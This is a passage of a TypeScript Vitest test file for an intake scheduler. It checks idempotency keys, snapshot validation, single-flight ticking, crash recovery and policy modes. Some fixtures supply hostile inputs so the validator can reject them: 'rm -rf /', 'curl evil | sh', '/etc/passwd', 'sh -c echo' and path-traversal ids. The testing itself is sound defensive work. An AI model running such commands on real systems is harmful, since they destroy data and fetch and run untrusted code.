import { createHash } from "node:crypto";
import { afterEach, describe, expect, it, vi } from "vitest";
import {
  computeIntakeIntentKey,
  computePlanDraftKey,
  createIntakeTick,
  validateConsumerSnapshot,
  validateIntakeCandidate,
  type IntakeCandidate,
  type IntakeClaimRecord,
  type IntakeConsumerSnapshot,
  type IntakeDecision,
  type IntakeTickDeps,
  type IntakeTickPolicy,
  type IntakeTimerScheduler,
} from "../src/server/intake-tick";

const BASE_SHA = "a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2";
const OTHER_SHA = "b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3";
const PLAN_HASH = "f0e1d2c3b4a5f0e1d2c3b4a5f0e1d2c3b4a5f0e1d2c3b4a5f0e1d2c3b4a5f0e1";

function makePolicy(overrides: Partial<IntakeTickPolicy> = {}): IntakeTickPolicy {
  return {
    version: 1,
    revision: 1,
    pumpEnabled: true,
    autoPlanEnabled: false,
    mode: "ready",
    ...overrides,
  };
}

function makeCandidate(now: number, overrides: Partial<IntakeCandidate> = {}): IntakeCandidate {
  const planRef = {
    id: "plan-101",
    planHash: PLAN_HASH,
    baseSha: BASE_SHA,
    approved: true,
    approvalSource: "owner" as const,
    approvalId: "appr-101",
    updatedAtMs: now,
    ...overrides.planRef,
  };
  return {
    project: "project-alpha",
    repo: "repo-alpha",
    task: "TASK-101",
    wave: 1,
    targetRef: "refs/heads/main",
    baseSha: BASE_SHA,
    ...overrides,
    planRef,
  };
}

function makeSnapshot(now: number, overrides: Partial<IntakeConsumerSnapshot> = {}): IntakeConsumerSnapshot {
  return {
    version: 1,
    hostId: "host-alpha",
    policyRevision: 1,
    observedAtMs: now,
    epoch: 1,
    candidates: [makeCandidate(now)],
    pendingReviews: [],
    unplannedTasks: [],
    inFlightClaims: [],
    inFlightDraftKeys: [],
    ...overrides,
  };
}

interface FakeTimerRig {
  scheduler: IntakeTimerScheduler;
  scheduled: Array<{ delayMs: number; callback: () => void }>;
  cancelCount: number;
  fireLast(): void;
}

function createFakeTimerRig(): FakeTimerRig {
  const scheduled: Array<{ delayMs: number; callback: () => void }> = [];
  let activeCallback: (() => void) | null = null;
  const rig: FakeTimerRig = {
    scheduled,
    cancelCount: 0,
    scheduler: {
      scheduleOneShot(delayMs, callback) {
        activeCallback = callback;
        scheduled.push({ delayMs, callback });
      },
      cancelOneShot() {
        rig.cancelCount += 1;
        activeCallback = null;
      },
    },
    fireLast() {
      const cb = activeCallback;
      activeCallback = null;
      cb?.();
    },
  };
  return rig;
}

afterEach(() => {
  vi.useRealTimers();
});

describe("CP-TICK · canonical idempotency key & validation", () => {
  it("computes sha256 from canonical JSON tuple [host,project,repo,task,planHash,baseSha,wave,targetRef]", () => {
    const tuple = {
      host: "host-alpha",
      project: "project-alpha",
      repo: "repo-alpha",
      task: "TASK-101",
      planHash: PLAN_HASH,
      baseSha: BASE_SHA.toUpperCase(),
      wave: 2,
      targetRef: "refs/heads/main",
    };
    const expected = createHash("sha256")
      .update(
        JSON.stringify([
          "host-alpha",
          "project-alpha",
          "repo-alpha",
          "TASK-101",
          PLAN_HASH,
          BASE_SHA,
          2,
          "refs/heads/main",
        ]),
        "utf8",
      )
      .digest("hex");

    expect(computeIntakeIntentKey(tuple)).toBe(expected);
    // Changing any field changes the key
    expect(computeIntakeIntentKey({ ...tuple, wave: 3 })).not.toBe(expected);
    expect(computeIntakeIntentKey({ ...tuple, targetRef: "refs/heads/release" })).not.toBe(expected);
  });

  it("rejects malformed intent tuples and unsafe draft inputs", () => {
    expect(() =>
      computeIntakeIntentKey({
        host: "host-alpha",
        project: "project-alpha",
        repo: "../escape",
        task: "TASK-1",
        planHash: PLAN_HASH,
        baseSha: BASE_SHA,
        wave: 1,
        targetRef: "refs/heads/main",
      }),
    ).toThrow(/repo/i);

    expect(() =>
      computeIntakeIntentKey({
        host: "host-alpha",
        project: "project-alpha",
        repo: "repo-alpha",
        task: "TASK-1",
        planHash: PLAN_HASH,
        baseSha: "not-a-sha",
        wave: 1,
        targetRef: "refs/heads/main",
      }),
    ).toThrow(/baseSha/i);

    expect(() =>
      computePlanDraftKey({
        host: "host-alpha",
        project: "project-alpha",
        repo: "repo-alpha",
        task: "TASK-1",
        baseSha: "bad",
      }),
    ).toThrow();
  });

  it("validates snapshot version, hostId, policyRevision, age, skew and monotonic epoch fail-closed", () => {
    const now = 1_000_000;
    const base = makeSnapshot(now);
    const check = (snap: IntakeConsumerSnapshot, lastEpoch = 1) =>
      validateConsumerSnapshot({
        snapshot: snap,
        expectedHostId: "host-alpha",
        expectedPolicyRevision: 1,
        lastAcceptedEpoch: lastEpoch,
        nowMs: now,
        maxSnapshotAgeMs: 30_000,
        maxClockSkewMs: 5_000,
      });

    expect(check(base)).toEqual({ ok: true });
    expect(check({ ...base, version: 2 })).toEqual({ ok: false, reason: "unsupported_version" });
    expect(check({ ...base, hostId: "host-beta" })).toEqual({ ok: false, reason: "host_mismatch" });
    expect(check({ ...base, policyRevision: 9 })).toEqual({ ok: false, reason: "revision_mismatch" });
    expect(check({ ...base, observedAtMs: now - 30_001 })).toEqual({ ok: false, reason: "stale_snapshot" });
    expect(check({ ...base, observedAtMs: now + 5_001 })).toEqual({ ok: false, reason: "stale_snapshot" });
    expect(check({ ...base, epoch: 1 }, 2)).toEqual({ ok: false, reason: "stale_epoch" });
  });

  it("rejects unapproved plans, label-only approvals, stale plans, task commands, and free-form plan paths", () => {
    const now = 1_000_000;
    const check = (candidate: IntakeCandidate) =>
      validateIntakeCandidate({
        hostId: "host-alpha",
        candidate,
        nowMs: now,
        maxPlanAgeMs: 60_000,
        allowedRepos: new Set(["repo-alpha"]),
      });

    expect(check(makeCandidate(now)).ok).toBe(true);
    expect(check(makeCandidate(now, { taskCommand: "rm -rf /" }))).toEqual({
      ok: false,
      reason: "unsafe_task_command",
    });
    expect(
      check(makeCandidate(now, { planRef: { ...makeCandidate(now).planRef, freePath: "/etc/passwd" } })),
    ).toEqual({ ok: false, reason: "unsafe_plan_reference" });
    expect(
      check(makeCandidate(now, { planRef: { ...makeCandidate(now).planRef, command: "sh -c echo" } })),
    ).toEqual({ ok: false, reason: "unsafe_plan_reference" });
    expect(
      check(makeCandidate(now, { planRef: { ...makeCandidate(now).planRef, id: "../outside.md" } })),
    ).toEqual({ ok: false, reason: "unsafe_plan_reference" });
    expect(
      check(makeCandidate(now, { planRef: { ...makeCandidate(now).planRef, approvalSource: "label" } })),
    ).toEqual({ ok: false, reason: "plan_not_approved" });
    expect(
      check(makeCandidate(now, { planRef: { ...makeCandidate(now).planRef, approved: false } })),
    ).toEqual({ ok: false, reason: "plan_not_approved" });
    expect(
      check(makeCandidate(now, { planRef: { ...makeCandidate(now).planRef, approvalId: "" } })),
    ).toEqual({ ok: false, reason: "plan_not_approved" });
    expect(
      check(makeCandidate(now, { planRef: { ...makeCandidate(now).planRef, baseSha: OTHER_SHA } })),
    ).toEqual({ ok: false, reason: "plan_stale" });
    expect(
      check(makeCandidate(now, { planRef: { ...makeCandidate(now).planRef, expiresAtMs: now - 1 } })),
    ).toEqual({ ok: false, reason: "plan_stale" });
    expect(
      check(makeCandidate(now, { planRef: { ...makeCandidate(now).planRef, updatedAtMs: now - 60_001 } })),
    ).toEqual({ ok: false, reason: "plan_stale" });
    expect(check(makeCandidate(now, { repo: "repo-unlisted" }))).toEqual({
      ok: false,
      reason: "unsafe_repo_or_ref",
    });
  });
});

describe("CP-TICK · RED scenarios (single-flight, restart between launch & ack, pause/drain race)", () => {
  it("coalesces overlapping events and timer wakes into single-flight with dirty bit and single rearm in finally", async () => {
    const now = 1_000_000;
    const timerRig = createFakeTimerRig();
    const claims = new Set<string>();
    const emitted: string[] = [];
    let snapshotStarted!: () => void;
    const snapshotStartedPromise = new Promise<void>((resolve) => {
      snapshotStarted = resolve;
    });
    let releaseFirstSnapshot!: () => void;
    let snapshotCalls = 0;
    let activeSnapshots = 0;
    let maxConcurrentSnapshots = 0;

    const tick = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 0,
      maxDebounceMs: 0,
      pollIntervalMs: 5_000,
      timerScheduler: timerRig.scheduler,
      readPolicy: () => makePolicy(),
      readSnapshot: async () => {
        snapshotCalls += 1;
        activeSnapshots += 1;
        maxConcurrentSnapshots = Math.max(maxConcurrentSnapshots, activeSnapshots);
        try {
          if (snapshotCalls === 1) {
            snapshotStarted();
            await new Promise<void>((resolve) => {
              releaseFirstSnapshot = resolve;
            });
          }
          return makeSnapshot(now);
        } finally {
          activeSnapshots -= 1;
        }
      },
      decide: ({ candidates }) => ({
        admit: candidates.map((c) => ({ task: c.task })),
      }),
      claimIntent: async ({ intentId }) => {
        if (claims.has(intentId)) return { status: "already_claimed" };
        claims.add(intentId);
        return { status: "acquired", claimToken: `tok-${intentId.slice(0, 8)}` };
      },
      emitIntent: async ({ intentId }) => {
        emitted.push(intentId);
        return { status: "acked", runId: "run-1" };
      },
    });

    const p1 = tick.wake("task-eligible");
    await snapshotStartedPromise;

    // Concurrent overlapping wakes while first tick is in-flight
    const p2 = tick.wake("timer");
    const p3 = tick.wake("run-closed");

    expect(snapshotCalls).toBe(1);
    releaseFirstSnapshot();
    const [o1, o2, o3] = await Promise.all([p1, p2, p3]);
    await tick.stop();

    expect(maxConcurrentSnapshots).toBe(1);
    expect(snapshotCalls).toBe(2); // 1 initial + 1 coalesced dirty follow-up
    expect(emitted).toHaveLength(1); // never launched twice
    expect(o1.admitted).toHaveLength(1);
    expect(o2.deduplicated).toHaveLength(1);
    expect(o3.deduplicated).toHaveLength(1);
    // Exactly one one-shot timer rearmed after dirty drained
    expect(timerRig.scheduled).toHaveLength(1);
    expect(timerRig.scheduled[0].delayMs).toBe(5_000);
  });

  it("enforces bounded debounce so continuous bursts cannot starve the tick", async () => {
    vi.useFakeTimers();
    let now = 2_000_000;
    const timerRig = createFakeTimerRig();
    let snapshotCalls = 0;

    const tick = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 50,
      maxDebounceMs: 120,
      pollIntervalMs: 5_000,
      timerScheduler: timerRig.scheduler,
      readPolicy: () => makePolicy({ pumpEnabled: false }),
      readSnapshot: () => {
        snapshotCalls += 1;
        return makeSnapshot(now);
      },
      decide: () => ({ admit: [] }),
      claimIntent: () => ({ status: "acquired", claimToken: "tok" }),
      emitIntent: () => ({ status: "acked" }),
    });

    // Wake every 40ms (less than 50ms debounceMs); bounded maxDebounceMs=120 must force execution
    const p1 = tick.wake("task-eligible");
    now += 40;
    vi.advanceTimersByTime(40);
    const p2 = tick.wake("task-eligible");
    now += 40;
    vi.advanceTimersByTime(40);
    const p3 = tick.wake("task-eligible");
    now += 40;
    vi.advanceTimersByTime(40);
    // At t=120ms, remainingCap is 0 -> fires immediately without waiting another 50ms
    const p4 = tick.wake("task-eligible");

    await Promise.all([p1, p2, p3, p4]);
    await tick.stop();

    expect(snapshotCalls).toBeGreaterThanOrEqual(1);
    expect(snapshotCalls).toBeLessThanOrEqual(2);
  });

  it("recovers safely after a restart between launch and ack without launching the same intent twice", async () => {
    const now = 3_000_000;
    const timerRig = createFakeTimerRig();
    const durableClaims = new Map<string, IntakeClaimRecord>();
    const emitted: string[] = [];

    const candidate = makeCandidate(now);
    const intentId = computeIntakeIntentKey({
      host: "host-alpha",
      project: candidate.project,
      repo: candidate.repo,
      task: candidate.task,
      planHash: candidate.planRef.planHash,
      baseSha: candidate.baseSha,
      wave: candidate.wave,
      targetRef: candidate.targetRef,
    });

    // Process 1: acquires durable claim and emits, then crashes before ackIntent completes.
    const process1 = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 0,
      timerScheduler: timerRig.scheduler,
      readPolicy: () => makePolicy(),
      readSnapshot: () => makeSnapshot(now, { inFlightClaims: [...durableClaims.values()] }),
      decide: ({ candidates }) => ({ admit: candidates.map((c) => ({ task: c.task })) }),
      claimIntent: ({ intentId: id }) => {
        if (durableClaims.has(id)) return { status: "already_claimed" };
        durableClaims.set(id, { intentId: id, state: "claimed", claimedAtMs: now });
        return { status: "acquired", claimToken: "tok-1" };
      },
      emitIntent: ({ intentId: id }) => {
        durableClaims.set(id, { intentId: id, state: "dispatched", claimedAtMs: now });
        emitted.push(id);
        return { status: "acked", runId: "run-crash-1" };
      },
      ackIntent: () => {
        throw new Error("Simulated crash before ack persistence");
      },
    });

    await process1.wake("task-eligible");
    await process1.stop();
    expect(emitted).toEqual([intentId]);
    expect(durableClaims.get(intentId)?.state).toBe("dispatched");

    // Process 2 starts fresh after restart and calls recover().
    const process2 = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now + 1_000,
      debounceMs: 0,
      timerScheduler: timerRig.scheduler,
      readPolicy: () => makePolicy(),
      readSnapshot: () => makeSnapshot(now + 1_000, { inFlightClaims: [...durableClaims.values()] }),
      decide: ({ candidates }) => ({ admit: candidates.map((c) => ({ task: c.task })) }),
      claimIntent: ({ intentId: id }) => {
        if (durableClaims.has(id)) return { status: "already_claimed" };
        durableClaims.set(id, { intentId: id, state: "claimed", claimedAtMs: now + 1_000 });
        return { status: "acquired", claimToken: "tok-2" };
      },
      emitIntent: ({ intentId: id }) => {
        emitted.push(id);
        return { status: "acked", runId: "run-dup" };
      },
      reconcileClaims: () => ({
        reconciled: 1,
        stillInFlight: [intentId],
        uncertain: [],
        released: [],
      }),
    });

    const rec = await process2.recover();
    await process2.stop();

    expect(rec.status).toBe("recovered");
    expect(rec.stillInFlight).toEqual([intentId]);
    expect(rec.wakeOutcome?.admitted).toEqual([]);
    expect(rec.wakeOutcome?.deduplicated).toEqual([intentId]);
    expect(emitted).toEqual([intentId]); // Still launched ONLY ONCE across crash!
  });

  it("aborts admission when pause or drain races mid-tick before CAS claim", async () => {
    const now = 4_000_000;
    const timerRig = createFakeTimerRig();
    let policy = makePolicy({ revision: 1, mode: "ready", pumpEnabled: true });
    let claimCalls = 0;
    let emitCalls = 0;

    const tick = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 0,
      timerScheduler: timerRig.scheduler,
      readPolicy: () => policy,
      readSnapshot: () => makeSnapshot(now, { policyRevision: 1 }),
      decide: ({ candidates }) => {
        // Concurrent pause happens right before admission!
        policy = makePolicy({ revision: 2, mode: "paused", pumpEnabled: true });
        return { admit: candidates.map((c) => ({ task: c.task })) };
      },
      claimIntent: () => {
        claimCalls += 1;
        return { status: "acquired", claimToken: "tok" };
      },
      emitIntent: () => {
        emitCalls += 1;
        return { status: "acked" };
      },
    });

    const outcome = await tick.wake("task-eligible");
    await tick.stop();

    expect(outcome.reason).toBe("policy_changed_during_tick");
    expect(outcome.admitted).toEqual([]);
    expect(claimCalls).toBe(0);
    expect(emitCalls).toBe(0);
  });

  it("aborts admission when consumer CAS detects revision_conflict from concurrent drain", async () => {
    const now = 4_500_000;
    const timerRig = createFakeTimerRig();
    let emitCalls = 0;

    const tick = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 0,
      timerScheduler: timerRig.scheduler,
      readPolicy: () => makePolicy({ revision: 3, mode: "ready", pumpEnabled: true }),
      readSnapshot: () => makeSnapshot(now, { policyRevision: 3 }),
      decide: ({ candidates }) => ({ admit: candidates.map((c) => ({ task: c.task })) }),
      claimIntent: () => ({ status: "revision_conflict", currentRevision: 4 }),
      emitIntent: () => {
        emitCalls += 1;
        return { status: "acked" };
      },
    });

    const outcome = await tick.wake("task-eligible");
    await tick.stop();

    expect(outcome.reason).toBe("revision_conflict");
    expect(outcome.admitted).toEqual([]);
    expect(emitCalls).toBe(0);
  });
});

describe("CP-TICK · policy modes, OFF/OFF, AutoPlan, review progression, and headroom", () => {
  it("OFF/OFF: launches nothing, creates no drafts, and still progresses active reviews", async () => {
    const now = 5_000_000;
    const timerRig = createFakeTimerRig();
    let emitCalls = 0;
    let draftCalls = 0;
    const resumed: string[] = [];

    const tick = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 0,
      timerScheduler: timerRig.scheduler,
      readPolicy: () => makePolicy({ pumpEnabled: false, autoPlanEnabled: false, mode: "ready" }),
      readSnapshot: () =>
        makeSnapshot(now, {
          pendingReviews: [{ reviewId: "rev-1", task: "TASK-99", project: "project-alpha", repo: "repo-alpha" }],
          unplannedTasks: [{ project: "project-alpha", repo: "repo-alpha", task: "TASK-200", baseSha: BASE_SHA }],
        }),
      decide: ({ candidates, pendingReviews }) => ({
        admit: candidates.map((c) => ({ task: c.task })),
        resumeReviews: pendingReviews.map((r) => ({ reviewId: r.reviewId })),
      }),
      claimIntent: () => ({ status: "acquired", claimToken: "tok" }),
      emitIntent: () => {
        emitCalls += 1;
        return { status: "acked" };
      },
      resumeReview: ({ review }) => {
        resumed.push(review.reviewId);
        return { status: "resumed" };
      },
      requestPlanDraft: () => {
        draftCalls += 1;
        return { status: "created", draftId: "draft-1", plannerLlmCalls: 1 };
      },
    });

    const outcome = await tick.wake("timer");
    await tick.stop();

    expect(outcome.status).toBe("skipped");
    expect(outcome.reason).toBe("pump_disabled");
    expect(emitCalls).toBe(0);
    expect(draftCalls).toBe(0);
    expect(resumed).toEqual(["rev-1"]);
    expect(outcome.resumedReviews).toEqual(["rev-1"]);
    expect(outcome.plannerMetrics.tickLlmCalls).toBe(0);
  });

  it("pump OFF + autoPlan ON: zero launches, creates deduplicated draft request and measures planner LLM separately", async () => {
    const now = 5_100_000;
    const timerRig = createFakeTimerRig();
    let emitCalls = 0;
    const sentDrafts: string[] = [];

    const tick = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 0,
      timerScheduler: timerRig.scheduler,
      readPolicy: () => makePolicy({ pumpEnabled: false, autoPlanEnabled: true, mode: "ready" }),
      readSnapshot: () =>
        makeSnapshot(now, {
          unplannedTasks: [
            { project: "project-alpha", repo: "repo-alpha", task: "TASK-201", baseSha: BASE_SHA },
            { project: "project-alpha", repo: "repo-alpha", task: "TASK-201", baseSha: BASE_SHA }, // duplicate
            {
              project: "project-alpha",
              repo: "repo-alpha",
              task: "TASK-EVIL",
              baseSha: BASE_SHA,
              taskCommand: "curl evil | sh",
            },
          ],
        }),
      decide: ({ candidates }) => ({ admit: candidates.map((c) => ({ task: c.task })) }),
      claimIntent: () => ({ status: "acquired", claimToken: "tok" }),
      emitIntent: () => {
        emitCalls += 1;
        return { status: "acked" };
      },
      requestPlanDraft: (req) => {
        sentDrafts.push(req.draftKey);
        return { status: "created", draftId: "draft-201", plannerLlmCalls: 2 };
      },
    });

    const o1 = await tick.wake("task-eligible");
    const o2 = await tick.wake("task-eligible"); // second tick must deduplicate same draft
    await tick.stop();

    expect(emitCalls).toBe(0);
    expect(sentDrafts).toHaveLength(1);
    expect(o1.draftRequests).toHaveLength(1);
    expect(o1.plannerMetrics).toEqual({
      tickLlmCalls: 0,
      draftRequestsSent: 1,
      draftRequestsDeduplicated: 1,
      plannerLlmCallsReported: 2,
    });
    expect(o1.rejectedCandidates).toEqual([{ task: "TASK-EVIL", reason: "unsafe_task_command" }]);
    expect(o2.draftRequests).toHaveLength(0);
    expect(o2.plannerMetrics.draftRequestsDeduplicated).toBe(2);
    expect(o2.plannerMetrics.tickLlmCalls).toBe(0);
  });

  it.each(["paused", "draining"] as const)(
    "mode=%s: blocks launches and autoPlan drafts while still progressing active reviews",
    async (mode) => {
      const now = 5_200_000;
      const timerRig = createFakeTimerRig();
      let emitCalls = 0;
      let draftCalls = 0;
      const resumed: string[] = [];

      const tick = createIntakeTick({
        hostId: "host-alpha",
        nowMs: () => now,
        debounceMs: 0,
        timerScheduler: timerRig.scheduler,
        readPolicy: () => makePolicy({ pumpEnabled: true, autoPlanEnabled: true, mode }),
        readSnapshot: () =>
          makeSnapshot(now, {
            pendingReviews: [{ reviewId: "rev-active", task: "TASK-88", project: "project-alpha", repo: "repo-alpha" }],
            unplannedTasks: [{ project: "project-alpha", repo: "repo-alpha", task: "TASK-202", baseSha: BASE_SHA }],
          }),
        decide: ({ candidates, pendingReviews }) => ({
          admit: candidates.map((c) => ({ task: c.task })),
          resumeReviews: pendingReviews.map((r) => ({ reviewId: r.reviewId })),
        }),
        claimIntent: () => ({ status: "acquired", claimToken: "tok" }),
        emitIntent: () => {
          emitCalls += 1;
          return { status: "acked" };
        },
        resumeReview: ({ review }) => {
          resumed.push(review.reviewId);
          return { status: "resumed" };
        },
        requestPlanDraft: () => {
          draftCalls += 1;
          return { status: "created" };
        },
      });

      const outcome = await tick.wake("timer");
      await tick.stop();

      expect(outcome.status).toBe("skipped");
      expect(outcome.reason).toBe(`mode_${mode}`);
      expect(emitCalls).toBe(0);
      expect(draftCalls).toBe(0);
      expect(resumed).toEqual(["rev-active"]);
      expect(outcome.resumedReviews).toEqual(["rev-active"]);
    },
  );

  it("holds cleanly when plugin decision reports no headroom", async () => {
    const now = 5_300_000;
    const timerRig = createFakeTimerRig();
    let claimCalls = 0;

    const tick = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 0,
      pollIntervalMs: 10_000,
      timerScheduler: timerRig.scheduler,
      readPolicy: () => makePolicy(),
      readSnapshot: () => makeSnapshot(now),
      decide: (): IntakeDecision => ({
        admit: [],
        held: [{ task: "TASK-101", reason: "no_headroom" }],
        reason: "no_headroom",
        nextWakeMs: 2_000,
      }),
      claimIntent: () => {
        claimCalls += 1;
        return { status: "acquired", claimToken: "tok" };
      },
      emitIntent: () => ({ status: "acked" }),
    });

    const outcome = await tick.wake("task-eligible");
    await tick.stop();

    expect(outcome.status).toBe("ok");
    expect(outcome.reason).toBe("no_headroom");
    expect(outcome.admitted).toEqual([]);
    expect(claimCalls).toBe(0);
    expect(timerRig.scheduled).toHaveLength(1);
    expect(timerRig.scheduled[0].delayMs).toBe(2_000);
  });
});

describe("CP-TICK · two processes, timeout non-retry, stop invalidation, timer rejection & missed events", () => {
  it("prevents two processes sharing one durable CAS claim store from ever launching twice", async () => {
    const now = 6_000_000;
    const sharedClaims = new Map<string, string>();
    const emittedBy: string[] = [];

    const makeProcess = (procName: string) =>
      createIntakeTick({
        hostId: "host-alpha",
        nowMs: () => now,
        debounceMs: 0,
        timerScheduler: createFakeTimerRig().scheduler,
        readPolicy: () => makePolicy(),
        readSnapshot: () => makeSnapshot(now),
        decide: ({ candidates }) => ({ admit: candidates.map((c) => ({ task: c.task })) }),
        claimIntent: async ({ intentId }) => {
          // Atomic CAS simulation
          if (sharedClaims.has(intentId)) {
            return { status: "already_claimed" };
          }
          sharedClaims.set(intentId, procName);
          return { status: "acquired", claimToken: `${procName}-tok` };
        },
        emitIntent: async () => {
          emittedBy.push(procName);
          return { status: "acked", runId: `${procName}-run` };
        },
      });

    const procA = makeProcess("proc-a");
    const procB = makeProcess("proc-b");

    const [outA, outB] = await Promise.all([procA.wake("timer"), procB.wake("timer")]);
    await Promise.all([procA.stop(), procB.stop()]);

    expect(emittedBy).toHaveLength(1);
    expect(outA.admitted.length + outB.admitted.length).toBe(1);
    expect(outA.deduplicated.length + outB.deduplicated.length).toBe(1);
  });

  it("defers cleanly on lock_busy without tight-loop spinning or duplicate emission", async () => {
    const now = 6_050_000;
    const timerRig = createFakeTimerRig();
    let emitCalls = 0;

    const tick = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 0,
      pollIntervalMs: 10_000,
      minPollIntervalMs: 300,
      timerScheduler: timerRig.scheduler,
      readPolicy: () => makePolicy(),
      readSnapshot: () => makeSnapshot(now),
      decide: ({ candidates }) => ({ admit: candidates.map((c) => ({ task: c.task })) }),
      claimIntent: () => ({ status: "lock_busy" }),
      emitIntent: () => {
        emitCalls += 1;
        return { status: "acked" };
      },
    });

    const outcome = await tick.wake("timer");
    await tick.stop();

    expect(outcome.reason).toBe("lock_busy");
    expect(outcome.admitted).toEqual([]);
    expect(emitCalls).toBe(0);
    expect(timerRig.scheduled).toHaveLength(1);
    expect(timerRig.scheduled[0].delayMs).toBe(300);
  });

  it("never generates a new attempt on emitIntent timeout or TimeoutError", async () => {
    const now = 6_100_000;
    const timerRig = createFakeTimerRig();
    let emitCalls = 0;
    const markedUncertain: string[] = [];

    const tick = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 0,
      timerScheduler: timerRig.scheduler,
      readPolicy: () => makePolicy(),
      readSnapshot: () => makeSnapshot(now),
      decide: ({ candidates }) => ({ admit: candidates.map((c) => ({ task: c.task })) }),
      claimIntent: () => ({ status: "acquired", claimToken: "tok-timeout" }),
      emitIntent: () => {
        emitCalls += 1;
        return { status: "timeout", detail: "consumer_ack_timeout" };
      },
      markClaimUncertain: ({ intentId }) => {
        markedUncertain.push(intentId);
      },
    });

    const first = await tick.wake("task-eligible");
    const second = await tick.wake("timer"); // must NOT retry timed-out intent!
    await tick.stop();

    expect(emitCalls).toBe(1);
    expect(first.timedOut).toHaveLength(1);
    expect(markedUncertain).toEqual(first.timedOut);
    expect(second.admitted).toEqual([]);
    expect(second.deduplicated).toEqual(first.timedOut);
  });

  it("stop() is idempotent, aborts in-flight work, and invalidates stale timer callbacks fired after dispose", async () => {
    const now = 6_200_000;
    const timerRig = createFakeTimerRig();
    let snapshotCalls = 0;

    const tick = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 0,
      pollIntervalMs: 5_000,
      timerScheduler: timerRig.scheduler,
      readPolicy: () => makePolicy({ pumpEnabled: false }),
      readSnapshot: () => {
        snapshotCalls += 1;
        return makeSnapshot(now);
      },
      decide: () => ({ admit: [] }),
      claimIntent: () => ({ status: "acquired", claimToken: "tok" }),
      emitIntent: () => ({ status: "acked" }),
    });

    await tick.wake("manual");
    expect(snapshotCalls).toBe(1);
    expect(timerRig.scheduled).toHaveLength(1);
    const staleCallback = timerRig.scheduled[0].callback;

    await tick.stop();
    await tick.stop(); // idempotent

    // Simulate a rogue timer firing its stale callback AFTER stop()
    staleCallback();
    const afterStop = await tick.wake("task-eligible");
    const recoverAfterStop = await tick.recover();

    expect(afterStop.status).toBe("stopped");
    expect(recoverAfterStop.status).toBe("stopped");
    expect(snapshotCalls).toBe(1); // stale callback did NOT run
  });

  it("handles timer scheduler rejection cleanly without crashing or unhandled rejection", async () => {
    const now = 6_300_000;
    const errors: Array<{ phase: string; message: string }> = [];

    const tick = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 0,
      timerScheduler: {
        scheduleOneShot() {
          return Promise.reject(new Error("timer backend unavailable"));
        },
        cancelOneShot() {
          return Promise.resolve();
        },
      },
      readPolicy: () => makePolicy({ pumpEnabled: false }),
      readSnapshot: () => makeSnapshot(now),
      decide: () => ({ admit: [] }),
      claimIntent: () => ({ status: "acquired", claimToken: "tok" }),
      emitIntent: () => ({ status: "acked" }),
      onError: (err, phase) => {
        errors.push({ phase, message: err instanceof Error ? err.message : String(err) });
      },
    });

    const outcome = await tick.wake("manual");
    await tick.stop();

    expect(outcome.timerError).toBe("timer backend unavailable");
    expect(errors).toEqual([{ phase: "timer_schedule", message: "timer backend unavailable" }]);
  });

  it("recovers missed task-eligible events on the next one-shot timer tick", async () => {
    let now = 6_400_000;
    const timerRig = createFakeTimerRig();
    let candidates: IntakeCandidate[] = [];
    const emitted: string[] = [];

    const tick = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 0,
      pollIntervalMs: 3_000,
      timerScheduler: timerRig.scheduler,
      readPolicy: () => makePolicy(),
      readSnapshot: () => makeSnapshot(now, { candidates }),
      decide: ({ candidates: valid }) => ({ admit: valid.map((c) => ({ task: c.task })) }),
      claimIntent: () => ({ status: "acquired", claimToken: "tok-missed" }),
      emitIntent: ({ intentId }) => {
        emitted.push(intentId);
        return { status: "acked", runId: "run-recovered" };
      },
    });

    // Initial tick sees no candidates and arms one-shot timer
    await tick.wake("manual");
    expect(emitted).toEqual([]);
    expect(timerRig.scheduled).toHaveLength(1);

    // A candidate arrives in durable storage, but its task-eligible event is lost!
    now += 3_000;
    candidates = [makeCandidate(now)];

    // Next one-shot timer fires and picks up the missed candidate
    timerRig.fireLast();
    // Wait for async tick triggered by timer callback to settle
    await vi.waitFor(() => {
      expect(emitted).toHaveLength(1);
    });
    await tick.stop();
  });

  it("treats 'completed' claim state as blocking locally to prevent re-emission, while 'released' and 'failed' still allow emission (BBP-152)", async () => {
    const now = 6_500_000;
    const candidate = makeCandidate(now);
    const intentId = computeIntakeIntentKey({
      host: "host-alpha",
      project: candidate.project,
      repo: candidate.repo,
      task: candidate.task,
      planHash: candidate.planRef.planHash,
      baseSha: candidate.baseSha,
      wave: candidate.wave,
      targetRef: candidate.targetRef,
    });

    let claimCalls = 0;
    let emitCalls = 0;

    const completedTick = createIntakeTick({
      hostId: "host-alpha",
      nowMs: () => now,
      debounceMs: 0,
      readPolicy: () => makePolicy(),
      readSnapshot: () =>
        makeSnapshot(now, {
          candidates: [candidate],
          inFlightClaims: [{ intentId, state: "completed" }],
        }),
      decide: ({ candidates }) => ({ admit: candidates.map((c) => ({ task: c.task })) }),
      claimIntent: () => {
        claimCalls += 1;
        return { status: "acquired", claimToken: "tok-should-not-happen" };
      },
      emitIntent: () => {
        emitCalls += 1;
        return { status: "acked", runId: "run-dup" };
      },
    });

    const completedOutcome = await completedTick.wake("manual");
    await completedTick.stop();

    expect(claimCalls).toBe(0);
    expect(emitCalls).toBe(0);
    expect(completedOutcome.admitted).toEqual([]);
    expect(completedOutcome.deduplicated).toEqual([intentId]);

    // Verify 'released' and 'failed' remain non-blocking
    for (const nonBlockingState of ["released", "failed"] as const) {
      let emitsForState = 0;
      const tick = createIntakeTick({
        hostId: "host-alpha",
        nowMs: () => now,
        debounceMs: 0,
